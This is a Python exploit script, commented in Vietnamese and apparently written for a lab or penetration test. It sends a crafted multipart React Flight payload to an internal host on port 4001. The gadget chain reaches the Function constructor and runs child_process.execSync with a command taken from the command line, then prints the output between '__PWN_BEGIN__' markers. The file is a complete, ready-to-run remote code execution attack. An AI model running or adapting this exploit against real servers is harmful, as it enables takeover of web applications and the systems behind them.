import http.client
import json
import random
import string
import sys

# Fire RCE qua portal (chinh la webserver host) - chay exploit tu may attacker
# Bang dung giao thuc HTTP POST payload Flight

# Khoang: host dung 4001 la react2shell (node), khong quan Apache
# Payload giong exploit-remote.py
CMD = sys.argv[1] if len(sys.argv) > 1 else "id; hostname; uname -a"
TARGET_PORT = 4001

def build_payload(prefix):
    return {
        "0": "$1",
        "1": {
            "status": "resolved_model",
            "reason": 0,
            "_response": "$4",
            "value": '{"then":"$3:map","0":{"then":"$B3"},"length":1}',
            "then": "$2:then",
        },
        "2": "$@3",
        "3": [],
        "4": {
            "_prefix": prefix,
            "_formData": {"get": "$3:constructor:constructor"},
            "_chunks": "$2:_response:_chunks",
        },
    }

def main():
    cmd = CMD
    # _prefix: log input + output + execSync
    prefix = (
        "(function(){"
        "var cp=process.mainModule.require('child_process');"
        "console.log('__EXEC_CMD__: ' + " + json.dumps(cmd) + ");"
        "var o=cp.execSync(" + json.dumps(cmd) + ",{encoding:'utf8',timeout:8000});"
        "console.log('__PWN_BEGIN__\\n'+o+'\\n__PWN_END__');"
        "})();//"
    )
    payload = build_payload(prefix)
    boundary = "----attacker" + "".join(random.choices(string.ascii_lowercase, k=8))
    chunks = []
    for k, v in payload.items():
        chunks.append(f"--{boundary}\r\n")
        chunks.append(f'Content-Disposition: form-data; name="{k}"\r\n\r\n')
        chunks.append(json.dumps(v))
        chunks.append("\r\n")
    chunks.append(f"--{boundary}--\r\n")
    body = "".join(chunks).encode()

    headers = {
        "Content-Type": f"multipart/form-data; boundary={boundary}",
        "User-Agent": "curl/8.0",
        "Content-Length": str(len(body)),
    }
    print(f"[*] Sent POST with payload {len(body)} bytes", flush=True)
    # Khong can doc body - server se thuc thi payload
    c = http.client.HTTPConnection('10.1.50.20', TARGET_PORT, timeout=15)
    c.request('POST', '/action', body=body, headers=headers)
    try:
        r = c.getresponse()
        print(f"[+] HTTP: {r.status}", flush=True)
        print(r.read()[:200], flush=True)
    except Exception as e:
        print(f"[!] Connection failed (expected - gadget chiem thenable): {e}", flush=True)

main()
